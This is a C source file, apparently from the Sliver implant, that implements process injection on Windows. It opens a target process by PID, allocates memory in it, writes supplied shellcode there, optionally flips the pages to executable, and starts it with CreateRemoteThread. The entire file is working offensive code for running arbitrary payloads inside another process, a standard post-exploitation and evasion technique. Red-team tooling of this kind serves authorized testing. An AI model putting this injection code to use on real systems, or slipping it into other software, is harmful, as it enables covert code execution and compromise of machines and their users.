/* src/platform/win32/inject.c - TaskReq: write shellcode into another process and run it. */
#if !defined(_WIN32)
#error "src/platform/win32/inject.c must only be compiled for win32 targets"
#endif

#include "sliver/inject.h"

#include "sliver/log.h"

#include <windows.h>

static unsigned long g_inject_error = 0;
static const char *g_inject_step = "";

unsigned long sliver_inject_last_error(void) { return g_inject_error; }
const char *sliver_inject_last_step(void) { return g_inject_step; }

int sliver_inject_shellcode(uint32_t pid, const unsigned char *data, size_t len, int rwx_pages) {
  HANDLE process;
  void *remote = NULL;
  HANDLE thread = NULL;
  DWORD old_protect = 0;
  int rc = -1;

  if (pid == 0 || data == NULL || len == 0) {
    return -1;
  }
  process = OpenProcess(PROCESS_CREATE_THREAD | PROCESS_QUERY_INFORMATION | PROCESS_VM_OPERATION |
                            PROCESS_VM_WRITE | PROCESS_VM_READ,
                        FALSE, (DWORD)pid);
  if (process == NULL) {
    g_inject_error = (unsigned long)GetLastError();
    g_inject_step = "OpenProcess";
    LOG_DEBUG("inject: OpenProcess(%lu) failed (%lu)", (unsigned long)pid, g_inject_error);
    return -1;
  }
  g_inject_error = 0;
  g_inject_step = "";
  remote = VirtualAllocEx(process, NULL, len, MEM_COMMIT | MEM_RESERVE,
                          rwx_pages ? PAGE_EXECUTE_READWRITE : PAGE_READWRITE);
  if (remote == NULL) {
    g_inject_error = (unsigned long)GetLastError();
    g_inject_step = "VirtualAllocEx";
    LOG_DEBUG("inject: VirtualAllocEx failed (%lu)", g_inject_error);
    goto cleanup;
  }
  if (!WriteProcessMemory(process, remote, data, len, NULL)) {
    g_inject_error = (unsigned long)GetLastError();
    g_inject_step = "WriteProcessMemory";
    LOG_DEBUG("inject: WriteProcessMemory failed (%lu)", g_inject_error);
    goto cleanup;
  }
  if (!rwx_pages) {
    /* Flip RW -> RX before the thread exists, so the payload is never both writable and
     * executable at the same time. */
    if (!VirtualProtectEx(process, remote, len, PAGE_EXECUTE_READ, &old_protect)) {
      g_inject_error = (unsigned long)GetLastError();
    g_inject_step = "VirtualProtectEx";
    LOG_DEBUG("inject: VirtualProtectEx failed (%lu)", g_inject_error);
      goto cleanup;
    }
  }
  thread = CreateRemoteThread(process, NULL, 0, (LPTHREAD_START_ROUTINE)remote, NULL, 0, NULL);
  if (thread == NULL) {
    g_inject_error = (unsigned long)GetLastError();
    g_inject_step = "CreateRemoteThread";
    LOG_DEBUG("inject: CreateRemoteThread failed (%lu)", g_inject_error);
    goto cleanup;
  }
  rc = 0;

cleanup:
  if (thread != NULL) {
    (void)CloseHandle(thread);
  }
  if (rc != 0 && remote != NULL) {
    (void)VirtualFreeEx(process, remote, 0, MEM_RELEASE);
  }
  (void)CloseHandle(process);
  return rc;
}
